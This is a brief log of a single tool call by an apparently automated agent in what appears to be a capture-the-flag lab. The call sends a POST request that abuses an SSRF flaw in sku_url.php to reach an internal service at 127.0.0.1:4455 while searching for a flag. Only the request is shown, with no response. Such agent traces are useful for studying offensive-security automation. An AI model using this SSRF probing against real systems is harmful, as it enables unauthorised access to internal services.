# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, probe additional internal API endpoints on 127.0.0.1:4455 via sku_url.php SSRF to find flag or exploitable paths","directly_call_identifier":"reassess_ssrf_internal_api_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

